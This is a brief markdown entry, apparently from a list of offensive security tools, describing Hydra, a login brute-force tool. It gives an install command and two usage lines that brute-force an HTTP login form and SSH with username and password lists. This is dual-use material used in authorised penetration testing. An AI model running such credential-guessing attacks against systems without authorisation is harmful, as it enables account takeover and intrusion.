---
name: "Hydra"
url: "https://github.com/vanhauser-thc/thc-hydra"
tagline: "Brute force tool"
order: 8
added: 2022-10-02
---

Nice tool for logon brute force attacks. Can bf a number of services including SSH, FTP, TELNET, HTTP etc.

**Install:** 

```bash
sudo apt install hydra
```

**Usage:**

```bash
hydra -L USER.TXT -P PASS.TXT 1.1.1.1 http-post-form "login.php:username-^USER^&password=^PASS^:Error"
hydra -L USER.TXT -P PASS.TXT 1.1.1.1 ssh
```

![image](https://user-images.githubusercontent.com/100603074/193459614-365876d5-09da-4f29-b850-0480944f0097.png)
